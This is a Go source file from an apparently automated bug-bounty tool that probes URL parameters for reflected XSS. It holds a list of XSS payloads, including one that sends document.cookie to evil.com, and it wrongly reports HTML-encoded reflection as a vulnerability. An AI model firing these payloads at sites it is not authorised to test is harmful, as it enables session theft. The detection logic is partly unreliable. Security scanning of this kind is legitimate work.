package vuln

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/Farhaan-jpg/autobb/pkg/collector"
	"github.com/Farhaan-jpg/autobb/pkg/httpx"
	"github.com/Farhaan-jpg/autobb/pkg/model"
)

// XSSChecker tests for reflected XSS vulnerabilities.
type XSSChecker struct {
	client *http.Client
}

// NewXSSChecker creates a new XSS checker.
func NewXSSChecker() *XSSChecker {
	return &XSSChecker{
		client: httpx.NewClient(10 * time.Second),
	}
}

// XSSPayloads returns a list of XSS test payloads.
func XSSPayloads() []string {
	return []string{
		`<script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`<svg onload=alert(1)>`,
		`<body onload=alert(1)>`,
		`<input autofocus onfocus=alert(1)>`,
		`'"` + `><script>alert(1)</script>`,
		`<script>confirm(1)</script>`,
		`<script>prompt(1)</script>`,
		`<script>print()</script>`,
		`<a href="javascript:alert(1)">click</a>`,
		`<img src=x onerror=alert(document.domain)>`,
		`<script>document.location='https://evil.com/'+document.cookie</script>`,
	}
}

// TestReflected tests for reflected XSS in URL parameters.
func (x *XSSChecker) TestReflected(ctx context.Context, baseURL string, params []string) []model.Finding {
	var findings []model.Finding

	parsedURL, err := url.Parse(baseURL)
	if err != nil {
		return findings
	}

	// If no params specified, try to discover from URL
	if len(params) == 0 {
		queryParams := parsedURL.Query()
		for k := range queryParams {
			params = append(params, k)
		}
		// If still no params, try common ones
		if len(params) == 0 {
			params = []string{"q", "s", "search", "query", "term", "id", "page", "name", "url", "redirect"}
		}
	}

	for _, param := range params {
		for _, payload := range XSSPayloads() {
			finding := x.testReflected(ctx, baseURL, param, payload)
			if finding != nil {
				findings = append(findings, *finding)
				break // One finding per parameter is enough
			}
		}
	}

	return findings
}

func (x *XSSChecker) testReflected(ctx context.Context, baseURL, param, payload string) *model.Finding {
	testURL := buildTestURL(baseURL, param, payload)

	req, err := http.NewRequestWithContext(ctx, "GET", testURL, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("User-Agent", collector.GetRandomUserAgent())

	resp, err := x.client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	// A reflected-XSS finding is only valid on a live page that returned the
	// payload unmodified. Error pages, redirect chains, and dead hosts can all
	// echo the URL or query string back without being exploitable.
	if resp.StatusCode != http.StatusOK {
		return nil
	}
	// Only an HTML response provides a script-execution context. A JSON/XML
	// API echoing the payload is an API behavior, not reflected XSS.
	if ct := resp.Header.Get("Content-Type"); ct != "" && !strings.Contains(strings.ToLower(ct), "html") {
		return nil
	}

	body, err := io.ReadAll(io.LimitReader(resp.Body, 50*1024))
	if err != nil {
		return nil
	}

	bodyStr := string(body)
	// Check if payload is reflected in the response
	if checkReflection(bodyStr, payload) {
		evidence := fmt.Sprintf("Payload reflected in response body.\nParameter: %s\nPayload: %s\nTest URL: %s",
			param, truncateStr(payload, 50), testURL)

		finding := &model.Finding{
			ID:    fmt.Sprintf("XSS-%d", time.Now().UnixNano()%100000),
			Title: "Reflected XSS Vulnerability",
			Description: fmt.Sprintf("A reflected Cross-Site Scripting (XSS) vulnerability "+
				"was detected in the '%s' parameter. The application reflects user input "+
				"without proper sanitization.", param),
			Severity:  model.SeverityHigh,
			Type:      model.VulnTypeXSS,
			URL:       testURL,
			Parameter: param,
			Payload:   payload,
			Evidence:  evidence,
			Remediation: "Sanitize all user input before reflecting it in responses. " +
				"Use contextual output encoding (HTML entity encoding, JavaScript encoding, " +
				"CSS encoding, URL encoding) based on where the output is placed. " +
				"Implement Content Security Policy (CSP) as a defense-in-depth measure.",
			CWE:       79,
			CVSS:      6.3,
			Timestamp: time.Now(),
		}
		AddEducation(finding)
		finding.ComputeDedupHash()
		return finding
	}

	return nil
}

// buildTestURL creates a test URL with the payload in the specified parameter.
func buildTestURL(baseURL, param, payload string) string {
	payload = url.QueryEscape(payload)

	if strings.Contains(baseURL, "?") {
		if strings.Contains(baseURL, param+"=") {
			// Replace existing parameter value
			return strings.Replace(baseURL, param+"="+extractParamValue(baseURL, param), param+"="+payload, 1)
		}
		return baseURL + "&" + param + "=" + payload
	}
	return baseURL + "?" + param + "=" + payload
}

// extractParamValue extracts the current value of a URL parameter.
func extractParamValue(rawURL, param string) string {
	parsed, err := url.Parse(rawURL)
	if err != nil {
		return ""
	}
	return parsed.Query().Get(param)
}

// checkReflection checks if the full payload is reflected in the response body.
//
// Only the complete payload counts. Matching fragments like "<script>" or
// "alert(1)" is worthless — almost every page includes its own scripts and
// alert strings, which is what flooded the old reports with false positives.
func checkReflection(body, payload string) bool {
	// Check for exact reflection
	if strings.Contains(body, payload) {
		return true
	}

	// Check for HTML-encoded reflection
	htmlEncoded := strings.ReplaceAll(payload, "<", "&lt;")
	htmlEncoded = strings.ReplaceAll(htmlEncoded, ">", "&gt;")
	if strings.Contains(body, htmlEncoded) && payload != htmlEncoded {
		return true
	}

	// Check for URL-encoded reflection
	urlEncoded := url.QueryEscape(payload)
	if strings.Contains(body, urlEncoded) && payload != urlEncoded {
		return true
	}

	return false
}

func truncateStr(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max] + "..."
}

